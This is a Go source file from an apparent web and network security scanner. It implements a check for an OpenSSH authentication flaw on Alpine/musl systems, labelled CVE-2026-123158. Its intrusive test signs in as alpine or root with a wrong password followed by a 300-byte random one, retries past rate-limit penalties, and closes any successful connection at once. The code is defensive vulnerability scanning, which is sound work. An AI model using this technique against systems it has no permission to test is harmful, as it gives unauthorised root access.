package ssh

import (
	"context"
	"slices"
	"strings"
	"time"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/internal/sshx"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(SSHole{}) }

const ruleSSHole = "ssh.openssh.cve-2026-123158"

// ssholeAccounts are the accounts whose password field is "*" on Alpine,
// as the researchers name them: the tiny-cloud images' user, and root
// (reachable only with PermitRootLogin yes).
var ssholeAccounts = []string{"alpine", "root"}

// ssholeResult is what the dangerous test found.
type ssholeResult struct {
	confirmed bool
	account   string
	tested    []string
}

// ssholeCandidate reports a server CVE-2026-123158 may affect: OpenSSH
// before 10.6p2 (from 7.3p1), with no distribution comment in its banner
// (the glibc distributions name themselves; Alpine doesn't), offering
// password sign-in.
func ssholeCandidate(b sshx.Banner, a *sshx.Auth) bool {
	return b.Product == "openssh" && b.Version != "" && b.Comments == "" &&
		cmp(b.Version, "7.3p1") >= 0 && cmp(b.Version, "10.6p2") < 0 &&
		a != nil && slices.Contains(a.Methods, "password")
}

// SSHole tests for CVE-2026-123158 ("sshole"): sshd before 10.6p2 on musl
// without PAM (Alpine) lets in an account whose password field is "*" for
// a password of 257 to 1024 bytes, as musl's crypt() returns "*" for one
// too long. For the accounts that have "*" on Alpine, it sends a short
// wrong password, then 300 random bytes, on one connection (the first
// attempt always fails, per the research). A real password never matches
// either. On success the connection is closed at once, with no session or
// channel: the issue is recorded, nothing is done with the access. It's
// dangerous: it's a sign-in attempt that succeeds where the flaw is.
type SSHole struct{}

func (SSHole) Meta() engine.Meta {
	return engine.Meta{
		ID:   "ssh.sshole",
		Name: "OpenSSH sshole (CVE-2026-123158)",
		Description: "Where the version and password sign-in allow it, signs in to alpine and root with a 300-byte random " +
			"password after a wrong one, and reports a sign-in (closed at once, nothing done).",
		Phase:         engine.PhaseFinal,
		Intrusiveness: engine.Dangerous,
		After:         []string{"ssh.auth"},
		Tags:          []string{"ssh", "cve"},
		Rules:         []string{ruleSSHole},
	}
}

func (SSHole) Run(ctx context.Context, env *engine.Env) error {
	s, ok := engine.Get(env.KB, serverFact)
	a, _ := engine.Get(env.KB, authFact)
	if !ok || !ssholeCandidate(s.Banner, a) {
		return nil
	}
	res := &ssholeResult{}
	defer engine.Set(env.KB, ssholeFact, res)
	for _, user := range ssholeAccounts {
		in, err := ssholeTry(ctx, env, user)
		if err != nil {
			if ctx.Err() != nil {
				return ctx.Err()
			}
			env.Note("CVE-2026-123158 not tested for " + user + ": " + err.Error())
			continue
		}
		res.tested = append(res.tested, user)
		if in {
			res.confirmed, res.account = true, user
			emit(env, ruleSSHole, finding.ConfidenceCertain, "", s.Banner.Raw, map[string]string{"account": user,
				"banner": s.Banner.Raw, "cve": "CVE-2026-123158",
				"how": "a random 300-byte password signed in to " + user + " (after a wrong short one); the connection was closed at once, " +
					"with no session opened"})
			return nil
		}
	}
	return nil
}

// assessSSHole reports a server the version and sign-in methods say may
// be affected (tentative), unless the dangerous test confirmed it.
func assessSSHole(env *engine.Env, b sshx.Banner) {
	a, _ := engine.Get(env.KB, authFact)
	if !ssholeCandidate(b, a) {
		return
	}
	res, tested := engine.Get(env.KB, ssholeFact)
	if tested && res.confirmed {
		return // reported, certain
	}
	how := b.Software + " is before 10.6p2 and offers password sign-in; on musl without PAM (Alpine) accounts whose " +
		"password field is \"*\" accept any password of 257 to 1024 bytes. The banner can't show musl, or an Alpine build " +
		"with the fix (they keep the upstream version)"
	data := map[string]string{"cve": "CVE-2026-123158", "software": b.Software, "banner": b.Raw}
	if tested && len(res.tested) > 0 {
		how += "; the dangerous test found no such sign-in for " + strings.Join(res.tested, " and ") + ", but other accounts may have \"*\""
		data["tested"] = strings.Join(res.tested, ", ")
	} else {
		how += "; --level dangerous tests it (ssh.sshole)"
	}
	data["how"] = how
	emit(env, ruleSSHole, finding.ConfidenceTentative, "", b.Raw, data)
}

// ssholeWaits are the pauses before trying again when the server drops
// the connection: OpenSSH 9.8 and later penalize an address for failed
// and invalid-user sign-ins (PerSourcePenalties), for seconds at a time.
var ssholeWaits = []time.Duration{10 * time.Second, 20 * time.Second, 30 * time.Second}

// ssholeTry sends user a short wrong password and then 300 random bytes,
// waiting out a penalty if the server drops the connection.
func ssholeTry(ctx context.Context, env *engine.Env, user string) (bool, error) {
	var err error
	for i := 0; i <= len(ssholeWaits); i++ {
		var in bool
		in, err = sshx.PasswordsAccepted(ctx, dialer(env), user, []string{inject.Letters(12), inject.Letters(300)}, timeout)
		if err == nil {
			return in, nil
		}
		if i == len(ssholeWaits) {
			break
		}
		env.Log.Debug("sshole: connection dropped, waiting", "user", user, "err", err)
		select {
		case <-ctx.Done():
			return false, ctx.Err()
		case <-time.After(ssholeWaits[i]):
		}
	}
	return false, err
}
